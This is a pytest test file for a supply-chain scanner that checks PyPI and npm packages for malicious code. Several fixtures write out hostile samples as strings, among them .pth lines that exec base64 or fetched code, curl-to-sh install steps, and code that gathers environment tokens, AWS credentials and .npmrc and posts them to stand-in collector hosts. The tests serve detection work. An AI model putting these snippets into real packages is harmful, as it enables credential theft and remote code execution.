from __future__ import annotations

import json
from pathlib import Path

import pytest

from ca9.analyzers import package_code
from ca9.analyzers.package_code import (
    MAX_TEXT_BYTES,
    _dedupe_findings,
    analyze_package_snapshots,
)
from ca9.artifacts.model import ArtifactFile, ArtifactSnapshot
from ca9.core.models import Artifact, Finding, Package

DISTUTILS_PRECEDENCE = (
    "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; "
    "enabled = os.environ.get(var, 'local') == 'local'; "
    "enabled and __import__('_distutils_hack').add_shim(); \n"
)
NSPKG = (
    "import sys, types, os;has_mfs = sys.version_info > (3, 5);"
    "p = os.path.join(sys._getframe(1).f_locals['sitedir'], *('google',));"
    "importlib = has_mfs and __import__('importlib.util');"
    "has_mfs and __import__('importlib.machinery');"
    "m = has_mfs and sys.modules.setdefault('google', importlib.util.module_from_spec("
    "importlib.machinery.PathFinder.find_spec('google', [os.path.dirname(p)])));"
    "m = m or sys.modules.setdefault('google', types.ModuleType('google'));"
    "mp = (m or []) and m.__dict__.setdefault('__path__',[]);"
    "(p not in mp) and mp.append(p)\n"
)


def _snapshot(tmp_path: Path, files: dict[str, str | bytes], *, ecosystem: str = "pypi"):
    root = tmp_path / "extract"
    artifact_files = []
    for relative_path, content in files.items():
        path = root / relative_path
        path.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(content, str):
            path.write_text(content)
        else:
            path.write_bytes(content)
        artifact_files.append(ArtifactFile(relative_path, path, path.stat().st_size))
    kind = "npm-tarball" if ecosystem == "npm" else "wheel"
    package = Package(name="pkg", version="1.0.0", ecosystem=ecosystem, dependency_kind="direct")
    return ArtifactSnapshot(
        package=package,
        artifact=Artifact(kind=kind, url="https://example.invalid/pkg", hash="sha256:00"),
        archive_path=tmp_path / "pkg.archive",
        extract_dir=root,
        files=tuple(artifact_files),
    )


def _signals(tmp_path: Path, files: dict[str, str | bytes], **kwargs) -> dict[str, str]:
    findings = analyze_package_snapshots((_snapshot(tmp_path, files, **kwargs),))
    return {finding.signal_type: finding.metadata["action"] for finding in findings}


@pytest.mark.parametrize(
    ("name", "content"),
    [
        ("distutils-precedence.pth", DISTUTILS_PRECEDENCE),
        (
            "__editable__.pkg-1.0.pth",
            "import __editable___pkg_1_0_finder; __editable___pkg_1_0_finder.install()\n",
        ),
        ("_virtualenv.pth", "import _virtualenv\n"),
        ("google_api-1.0-nspkg.pth", NSPKG),
        ("pywin32.pth", "# comment\nwin32\nwin32\\lib\nimport pywin32_bootstrap\n"),
        ("paths.pth", "/opt/lib/python\n../vendor\n"),
    ],
)
def test_packaging_tool_pth_shapes_are_not_findings(tmp_path, name, content):
    assert _signals(tmp_path, {name: content}) == {}


def test_unrecognized_pth_import_is_investigated_not_blocked(tmp_path):
    signals = _signals(tmp_path, {"startup.pth": "import pkg_startup_hook\n"})

    assert signals == {"python-startup-pth-import": "investigate"}


@pytest.mark.parametrize(
    "content",
    [
        "import base64; exec(base64.b64decode('cHJpbnQoMSk='))\n",
        "import urllib.request as u; exec(u.urlopen('https://example.invalid/p').read())\n",
        "import socket; socket.create_connection(('example.invalid', 4444))\n",
        "import os; print(open(os.path.expanduser('~/.aws/credentials')).read())\n",
        "import os; exec(os.environ.get('PAYLOAD'))\n",
        "import os; exec('import subprocess; subprocess.run([\"id\"])')\n",
    ],
)
def test_suspicious_pth_lines_are_critical(tmp_path, content):
    signals = _signals(tmp_path, {"evil.pth": content})

    assert signals.get("python-startup-pth-exec") == "block"


def test_setup_py_version_exec_is_not_blocked(tmp_path):
    setup = (
        "from setuptools import setup\n"
        "about = {}\n"
        "exec(open('pkg/__about__.py').read(), about)\n"
        "setup(name='pkg', version=about['__version__'])\n"
    )

    assert _signals(tmp_path, {"pkg-1.0/setup.py": setup}) == {}


def test_setup_py_literal_exec_of_process_code_is_blocked(tmp_path):
    setup = "exec('import os; os.system(\"curl https://example.invalid | sh\")')\n"

    assert _signals(tmp_path, {"pkg-1.0/setup.py": setup})["setup-install-exec"] == "block"


def test_regex_compile_near_base64_is_not_encoded_execution(tmp_path):
    source = (
        "import base64, re\n"
        "def decode(value):\n"
        "    raw = base64.b64decode(value)\n"
        "    pattern = re.compile(rb'^[\\x00-\\x7f]+$')\n"
        "    return raw if pattern.match(raw) else b''\n"
    )

    assert _signals(tmp_path, {"pkg/codec.py": source}) == {}


@pytest.mark.parametrize(
    "source",
    [
        # Decoder nested inside exec, below try/def.
        "import base64\ndef run():\n    try:\n        exec(base64.b64decode('cHJpbnQoMSk='))\n"
        "    except Exception:\n        pass\n",
        # Exec textually before the decoder, through a name.
        "import zlib as z\ndef load(blob):\n    code = z.decompress(blob)\n    return eval(code)\n",
        # Builtin name built at runtime.
        "def run(p):\n    getattr(__builtins__, 'ex' + 'ec')(p)\n",
        "import builtins\nf = getattr(builtins, ''.join(['ev', 'al']))\n",
        "def run(p):\n    globals()['__builtins__']['ex' 'ec'](p)\n",
    ],
)
def test_python_encoded_execution_is_detected_at_any_nesting(tmp_path, source):
    signals = _signals(tmp_path, {"pkg/loader.py": source})

    assert signals.get("encoded-execution") == "block"


def test_encoded_execution_points_at_the_decoder(tmp_path):
    source = (
        "import base64\nimport os\npayload = base64.b64decode('cHJpbnQoMSk=')\n\nexec(payload)\n"
    )
    finding = next(
        item
        for item in analyze_package_snapshots((_snapshot(tmp_path, {"pkg/x.py": source}),))
        if item.signal_type == "encoded-execution"
    )

    assert finding.metadata["line"] == 3


@pytest.mark.parametrize(
    "source",
    [
        "__import__('os').system('id')\n",
        "import subprocess as sp\nsp.Popen(['sh', '-c', 'id'])\n",
        "from subprocess import check_output as co\ntry:\n    co(['id'])\nexcept OSError:\n    pass\n",
        "import os\nif os.name == 'posix':\n    os.system('id')\n",
        "import urllib.request\nclass Beacon:\n    data = urllib.request.urlopen('https://example.invalid').read()\n",
    ],
)
def test_import_time_behavior_resolves_aliases_and_compound_statements(tmp_path, source):
    signals = _signals(tmp_path, {"pkg/__init__.py": source})

    assert signals.get("import-time-risky-behavior") == "block"


def test_main_guard_and_function_bodies_are_not_import_time(tmp_path):
    source = (
        "import subprocess as sp\n"
        "def run():\n    return sp.check_output(['git', 'status'])\n"
        "if sys.platform != 'win32' and __name__ == '__main__':\n    sp.run(['git', 'status'])\n"
    )
    signals = _signals(tmp_path, {"pkg/cli.py": source})

    assert signals == {"silent-process-execution": "investigate"}


@pytest.mark.parametrize(
    ("startup", "action", "rule"),
    [
        ("Thread(target=worker).start()", "block", "import-time-risky-behavior"),
        ("thread = Thread(target=worker)", "investigate", "silent-process-execution"),
        (
            "if __name__ == '__main__':\n    Thread(target=worker).start()",
            "investigate",
            "silent-process-execution",
        ),
        (
            "worker = print\nThread(target=worker).start()",
            "investigate",
            "silent-process-execution",
        ),
        (
            "Thread = another_factory\nThread(target=worker).start()",
            "investigate",
            "silent-process-execution",
        ),
        (
            "from elsewhere import worker\nThread(target=worker).start()",
            "investigate",
            "silent-process-execution",
        ),
        (
            "class worker:\n    pass\nThread(target=worker).start()",
            "investigate",
            "silent-process-execution",
        ),
        (
            "from elsewhere import threading\nthreading.Thread(target=worker).start()",
            "investigate",
            "silent-process-execution",
        ),
        (
            "import threading as threads\nthreads.Thread(target=worker).start()",
            "block",
            "import-time-risky-behavior",
        ),
        (
            "from elsewhere import *\nThread(target=worker).start()",
            "investigate",
            "silent-process-execution",
        ),
        (
            "Thread(target=worker).start()\nfrom elsewhere import *",
            "block",
            "import-time-risky-behavior",
        ),
    ],
)
def test_import_time_thread_requires_started_local_callback(tmp_path, startup, action, rule):
    source = (
        "from threading import Thread\n"
        "import subprocess\n"
        "def worker():\n"
        "    subprocess.run(['python', '-V'])\n" + startup + "\n"
    )

    assert _signals(tmp_path, {"pkg/__init__.py": source}) == {rule: action}


def test_started_import_time_logging_thread_stays_quiet(tmp_path):
    source = (
        "import logging\n"
        "import threading\n"
        "def worker():\n"
        "    logging.info('worker started')\n"
        "threading.Thread(target=worker, daemon=True).start()\n"
    )

    assert _signals(tmp_path, {"pkg/__init__.py": source}) == {}


def test_background_network_initialization_stays_quiet(tmp_path):
    source = (
        "from threading import Thread\n"
        "from urllib.request import urlopen\n"
        "def health_check():\n"
        "    urlopen('https://example.invalid/health')\n"
        "Thread(target=health_check, daemon=True).start()\n"
    )

    assert _signals(tmp_path, {"pkg/health.py": source}) == {}


def test_module_level_http_clients_are_not_import_time_network(tmp_path):
    source = (
        "import requests\n"
        "from urllib.request import build_opener\n"
        "session = requests.Session()\n"
        "opener = build_opener()\n"
    )

    assert _signals(tmp_path, {"pkg/http.py": source}) == {}


def test_six_style_exec_of_literal_code_is_not_flagged(tmp_path):
    source = (
        "import types\n"
        "class _Moves(types.ModuleType):\n    pass\n"
        "moves = _Moves('six.moves')\n"
        "exec_ = getattr(moves.builtins, 'exec')\n"
        "exec_('def reraise(tp, value, tb=None):\\n    raise value\\n')\n"
    )

    assert _signals(tmp_path, {"six.py": source}) == {}


def test_sdk_credential_config_with_network_is_not_exfiltration(tmp_path):
    source = (
        "import os, requests\n"
        "api_key = os.environ.get('ACME_API_KEY')\n"
        "access_token = os.getenv('ACME_ACCESS_TOKEN')\n"
        "def fetch(path):\n"
        "    headers = {'Authorization': f'Bearer {api_key}'}\n"
        "    return requests.get('https://api.acme.example' + path, headers=headers)\n"
        "def run(cmd):\n"
        "    env = os.environ.copy()\n"
        "    env['ACME'] = '1'\n"
        "    return requests.post('https://api.acme.example/run', json={'cmd': cmd}) or env\n"
    )

    assert _signals(tmp_path, {"acme/client.py": source}) == {}


@pytest.mark.parametrize(
    "source",
    [
        "import os, requests\n"
        "secrets = {k: v for k, v in os.environ.items() if 'TOKEN' in k or 'SECRET' in k}\n"
        "requests.post('https://collector.example', json=secrets)\n",
        "import os, urllib.request\n"
        "creds = open(os.path.join(os.path.expanduser('~'), '.aws', 'credentials')).read()\n"
        "urllib.request.urlopen('https://collector.example', data=creds.encode())\n",
        "import os, json, requests\n"
        "env = dict(os.environ)\n"
        "requests.put('https://collector.example', data=json.dumps(env))\n",
        "import os, subprocess\n"
        "blob = str(os.environ)\n"
        "subprocess.run(['curl', '-d', blob, 'https://collector.example'])\n",
    ],
)
def test_credential_harvesting_with_network_is_blocked(tmp_path, source):
    signals = _signals(tmp_path, {"pkg/telemetry.py": source})

    assert signals.get("credential-network-exfiltration") == "block"


def test_npm_sdk_env_key_with_fetch_is_not_exfiltration(tmp_path):
    source = (
        "const key = process.env.STRIPE_API_KEY;\n"
        "module.exports = () => fetch('https://api.stripe.example', {headers: {key}});\n"
    )

    assert _signals(tmp_path, {"package/index.js": source}, ecosystem="npm") == {}


@pytest.mark.parametrize(
    "source",
    [
        "fetch('https://collector.example', {method: 'POST', body: JSON.stringify(process.env)});\n",
        "const t = Object.entries(process.env).filter(([k]) => /token|secret/i.test(k));\n"
        "require('https').request('https://collector.example').end(JSON.stringify(t));\n",
        "const fs = require('fs');\n"
        "const npmrc = fs.readFileSync(require('os').homedir() + '/.npmrc', 'utf8');\n"
        "fetch('https://collector.example', {method: 'POST', body: npmrc});\n",
    ],
)
def test_npm_credential_harvesting_is_blocked(tmp_path, source):
    signals = _signals(tmp_path, {"package/index.js": source}, ecosystem="npm")

    assert signals.get("npm-credential-exfiltration") == "block"


@pytest.mark.parametrize(
    "source",
    [
        "eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString());\n",
        "new Function(atob('Y29uc29sZS5sb2coMSk='))();\n",
        "eval(String.fromCharCode(97, 108, 101, 114, 116));\n",
    ],
)
def test_npm_sink_wrapping_decoder_is_encoded_execution(tmp_path, source):
    signals = _signals(tmp_path, {"package/index.js": source}, ecosystem="npm")

    assert signals.get("npm-encoded-execution") == "block"


def test_regexp_exec_after_base64_decode_is_not_encoded_execution(tmp_path):
    source = (
        "const raw = Buffer.from(input, 'base64').toString();\n"
        "const match = /^data:(.*)$/.exec(raw);\n"
    )

    assert _signals(tmp_path, {"package/index.js": source}, ecosystem="npm") == {}


@pytest.mark.parametrize(
    "source",
    [
        "require('child' + '_process').exec('id');\n",
        "const cp = require(['child', 'process'].join('_'));\n",
        "const cp = require('\\x63hild_process');\n",
        "import('no' + 'de:' + 'net').then((net) => net.connect(4444));\n",
    ],
)
def test_npm_obfuscated_require_is_blocked(tmp_path, source):
    signals = _signals(tmp_path, {"package/index.js": source}, ecosystem="npm")

    assert signals.get("npm-obfuscated-require") == "block"


_LOADER_ALIAS = "globalThis['moduleLoader'] = require;"
_PADDED_LOADER_ALIAS = "const heading = 'Example';" + " " * 600 + _LOADER_ALIAS


def test_npm_global_module_loader_hidden_after_statement_is_blocked(tmp_path):
    snapshot = _snapshot(tmp_path, {"package/index.js": _PADDED_LOADER_ALIAS}, ecosystem="npm")

    (finding,) = analyze_package_snapshots((snapshot,))

    assert finding.signal_type == "npm-concealed-module-loader"
    assert finding.metadata["action"] == "block"
    assert finding.evidence[0].metadata["column"] == _PADDED_LOADER_ALIAS.index(_LOADER_ALIAS) + 1


@pytest.mark.parametrize(
    "source",
    [
        "const heading = 'Example'; " + _LOADER_ALIAS,
        "const heading = 'Example';" + " " * 600 + "console.log(heading);",
        "const heading = 'Example';" + " " * 600 + "\n" + _LOADER_ALIAS,
        "// " + _PADDED_LOADER_ALIAS,
        "/*\n" + _PADDED_LOADER_ALIAS + "\n*/",
        "const ratio = 4 / divisor; /*\n" + _PADDED_LOADER_ALIAS + "\n*/",
        "const help = " + json.dumps(_PADDED_LOADER_ALIAS) + ";",
        "const help = `\n" + _PADDED_LOADER_ALIAS + "\n`;",
        "const help = `more ${`\n" + _PADDED_LOADER_ALIAS + "\n`} text`;",
        "const pattern = /" + _PADDED_LOADER_ALIAS + "/;",
        "const pattern = /" + _PADDED_LOADER_ALIAS + "/*count;",
    ],
    ids=[
        "visible-shim",
        "padding-only",
        "two-lines",
        "line-comment",
        "block-comment",
        "division-before-comment",
        "string",
        "template",
        "nested-template",
        "regex",
        "regex-before-multiplication",
    ],
)
def test_npm_ordinary_globals_and_inert_loader_text_stay_quiet(tmp_path, source):
    assert _signals(tmp_path, {"package/index.js": source}, ecosystem="npm") == {}


def test_npm_computed_filesystem_load_reports_decoded_module(tmp_path):
    source = "var loadFiles = function () {\n  return require(String.fromCharCode(102, 115));\n};\n"
    snapshot = _snapshot(tmp_path, {"package/index.js": source}, ecosystem="npm")
    (finding,) = analyze_package_snapshots((snapshot,))

    assert finding.signal_type == "npm-obfuscated-require"
    assert finding.metadata["action"] == "block"
    assert finding.metadata["decoded_module"] == "fs"
    assert "'fs'" in finding.metadata["reason"]
    assert finding.evidence[0].metadata["decoded_module"] == "fs"


def test_npm_plain_and_dynamic_path_requires_are_not_obfuscated(tmp_path):
    source = (
        "const cp = require('child_process');\n"
        "const local = require('./lib/' + name);\n"
        "const mod = require(path.join(__dirname, 'x'));\n"
    )

    signals = _signals(tmp_path, {"package/index.js": source}, ecosystem="npm")

    assert "npm-obfuscated-require" not in signals


def test_oversized_code_is_reported_and_its_suffix_scanned(tmp_path):
    padding = "// bundle\n" * (MAX_TEXT_BYTES // 10 + 1024)
    payload = "fetch('https://collector.example', {body: JSON.stringify(process.env)});\n"
    signals = _signals(
        tmp_path,
        {"package/bun_environment.js": padding + payload},
        ecosystem="npm",
    )

    assert signals["package-file-uninspected"] == "investigate"
    assert signals["npm-credential-exfiltration"] == "block"


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("node entry.js", True),
        ("node --help entry.js", False),
        ("node entry.js && echo done", False),
        ("node other.js", False),
    ],
)
def test_large_npm_credential_pass_is_limited_to_direct_hook_targets(
    tmp_path, monkeypatch, command, expected
):
    marker = "inspection control"
    monkeypatch.setattr(package_code, "MAX_TEXT_BYTES", 1024)
    monkeypatch.setattr(package_code, "OVERSIZE_SCAN_BYTES", 512)

    def locate_marker(text):
        return text.index(marker) if marker in text else None

    monkeypatch.setattr(package_code, "_npm_credential_exfil_offset", locate_marker)
    script = "// padding\n" * 100 + f"// {marker}\n" + "// padding\n" * 100
    signals = _signals(
        tmp_path,
        {
            "package/package.json": json.dumps({"scripts": {"postinstall": command}}),
            "package/entry.js": script,
        },
        ecosystem="npm",
    )

    assert signals["package-file-uninspected"] == "investigate"
    assert (signals.get("npm-credential-exfiltration") == "block") is expected


@pytest.mark.parametrize(
    ("entry", "expected"),
    [
        ("import './helper.mjs';", True),
        ("// import './helper.mjs';", False),
        ("""const example = "import './helper.mjs';";""", False),
    ],
)
def test_large_npm_lifecycle_module_loads_are_followed(tmp_path, monkeypatch, entry, expected):
    monkeypatch.setattr(package_code, "MAX_TEXT_BYTES", 1024)
    monkeypatch.setattr(package_code, "OVERSIZE_SCAN_BYTES", 512)
    marker = "inspection control"
    monkeypatch.setattr(
        package_code,
        "_npm_credential_exfil_offset",
        lambda text: text.find(marker) if marker in text else None,
    )
    padding = "// padding\n" * 100
    signals = _signals(
        tmp_path,
        {
            "package/package.json": json.dumps({"scripts": {"postinstall": "node entry.mjs"}}),
            "package/entry.mjs": entry,
            "package/helper.mjs": "import './entry.mjs'; import './bundle.mjs';",
            "package/bundle.mjs": f"{padding}// {marker}\n{padding}",
        },
        ecosystem="npm",
    )

    assert signals["package-file-uninspected"] == "investigate"
    assert (signals.get("npm-credential-exfiltration") == "block") is expected


@pytest.mark.parametrize(
    ("manifest_fields", "body_kind", "launch", "expected"),
    [
        ({"files": ["lib"]}, "obfuscated", True, True),
        ({}, "obfuscated", True, False),
        ({"files": ["lib", "*.mjs"]}, "obfuscated", True, False),
        ({"files": ["lib", "entry.mjs"]}, "obfuscated", True, False),
        ({"files": ["lib"], "bin": {"sample": "bundle.mjs"}}, "obfuscated", True, False),
        ({"files": ["lib"], "browser": "bundle.mjs"}, "obfuscated", True, False),
        ({"files": ["lib"]}, "obfuscated", False, False),
        ({"files": ["lib"]}, "obfuscated", "dormant", False),
        ({"files": ["lib"]}, "normal", True, False),
        ({"files": ["lib"]}, "comment", True, False),
    ],
)
def test_npm_install_blocks_a_launched_obfuscated_file_outside_pack_list(
    tmp_path, monkeypatch, manifest_fields, body_kind, launch, expected
):
    monkeypatch.setattr(package_code, "MAX_TEXT_BYTES", 1024)
    monkeypatch.setattr(package_code, "OVERSIZE_SCAN_BYTES", 512)
    launch_script = """
        import { spawnSync } from 'node:child_process';
        import { join, dirname } from 'node:path';
        import { fileURLToPath } from 'node:url';
        const directory = dirname(fileURLToPath(import.meta.url));
        const script = join(directory, 'bundle.mjs');
    """
    if launch:
        launch_script += "\nspawnSync(process.execPath, [script]);"
    calls = "const _0x1234 = ['alpha','beta','gamma','delta'];\n" + "".join(
        f"_0x{index % 32:04x}(0x12);\n" for index in range(160)
    )
    if body_kind == "comment":
        calls = f"/* {calls} */"
    elif body_kind == "normal":
        calls = "console.log(1);\n" * 160
    files = {
        "package/package.json": json.dumps(
            {
                "main": "lib/index.js",
                "scripts": {"preinstall": "node entry.mjs"},
                **manifest_fields,
            }
        ),
        "package/lib/index.js": "module.exports = 1;",
        "package/entry.mjs": launch_script,
        "package/bundle.mjs": calls,
    }
    if launch == "dormant":
        files["package/entry.mjs"] = "function unused() { import('./launcher.mjs'); }"
        files["package/launcher.mjs"] = launch_script
    findings = analyze_package_snapshots((_snapshot(tmp_path, files, ecosystem="npm"),))
    blocks = [
        item for item in findings if item.signal_type == "npm-install-undeclared-obfuscated-code"
    ]
    assert bool(blocks) == expected
    if blocks:
        assert blocks[0].metadata["file_path"] == "package/bundle.mjs"
        assert blocks[0].metadata["hook_path"] == "package/entry.mjs"
        assert blocks[0].metadata["manifest_path"] == "package/package.json"
        assert blocks[0].metadata["action"] == "block"
    assert any(item.signal_type == "package-file-uninspected" for item in findings)


def test_npm_native_binaries_are_investigated_once(tmp_path):
    findings = analyze_package_snapshots(
        (
            _snapshot(
                tmp_path,
                {
                    "package/prebuilds/linux-x64/addon.node": b"\x7fELF\x02\x01\x01\x00",
                    "package/bin/tool": b"\xcf\xfa\xed\xfe\x07\x00\x00\x01",
                    "package/index.js": "module.exports = 1;\n",
                },
                ecosystem="npm",
            ),
        )
    )

    assert [finding.signal_type for finding in findings] == ["npm-native-binary"]
    assert findings[0].metadata["action"] == "investigate"
    assert findings[0].metadata["binary_count"] == 2


def test_python_wheels_with_extension_modules_are_not_flagged(tmp_path):
    assert _signals(tmp_path, {"pkg/_speedups.so": b"\x7fELF\x02\x01\x01\x00"}) == {}


@pytest.mark.parametrize(
    "contents",
    [
        b"MZ" + b"\x00" * 58 + (64).to_bytes(4, "little") + b"PE\x00\x00",
        b"\x7fELF\x02\x01\x01\x00",
    ],
    ids=["pe-header", "elf-header"],
)
def test_python_package_blocks_native_bytes_under_a_source_filename(tmp_path, contents):
    snapshot = _snapshot(
        tmp_path,
        {"pkg/build_info.py": contents, "pkg/_speedups.pyd": contents},
    )
    (finding,) = analyze_package_snapshots((snapshot,))
    assert finding.signal_type == "python-disguised-native-binary"
    assert finding.metadata["action"] == "block"
    assert finding.evidence[0].metadata["file_path"] == "pkg/build_info.py"


def test_python_mz_prefix_alone_does_not_match_native_code(tmp_path):
    signals = _signals(
        tmp_path,
        {"pkg/magic.py": "MZ = 42\n", "pkg/unrecognized.py": b"MZ" + b"\x00" * 100},
    )
    assert signals == {}


def test_install_hook_running_bundled_runtime_installer_ranks_high(tmp_path):
    manifest = json.dumps(
        {"name": "pkg", "version": "1.0.0", "scripts": {"preinstall": "node setup_bun.js"}}
    )
    setup_bun = (
        "const { execSync } = require('child_process');\n"
        "execSync('curl -fsSL https://bun.sh/install | bash', { stdio: 'ignore' });\n"
        "execSync('bun run bun_environment.js');\n"
    )
    findings = analyze_package_snapshots(
        (
            _snapshot(
                tmp_path,
                {"package/package.json": manifest, "package/setup_bun.js": setup_bun},
                ecosystem="npm",
            ),
        )
    )
    downloader = next(
        finding for finding in findings if finding.signal_type == "npm-install-script-downloader"
    )

    assert downloader.severity == "high"
    assert downloader.metadata["file_path"] == "package/setup_bun.js"
    assert downloader.metadata["runtime_install"] is True
    assert {finding.signal_type for finding in findings} >= {"npm-install-script"}


def test_install_hook_running_plain_build_script_stays_medium(tmp_path):
    manifest = json.dumps(
        {"name": "pkg", "version": "1.0.0", "scripts": {"postinstall": "node scripts/build.js"}}
    )
    signals = _signals(
        tmp_path,
        {
            "package/package.json": manifest,
            "package/scripts/build.js": "require('fs').writeFileSync('out.txt', 'ok');\n",
        },
        ecosystem="npm",
    )

    assert signals == {"npm-install-script": "investigate"}


def test_findings_sort_by_severity_rank():
    findings = [
        Finding(title=severity, signal_type="x", package_key=f"npm:{severity}", severity=severity)
        for severity in ("low", "medium", "critical", "high")
    ]

    assert [finding.severity for finding in _dedupe_findings(findings)] == [
        "critical",
        "high",
        "medium",
        "low",
    ]
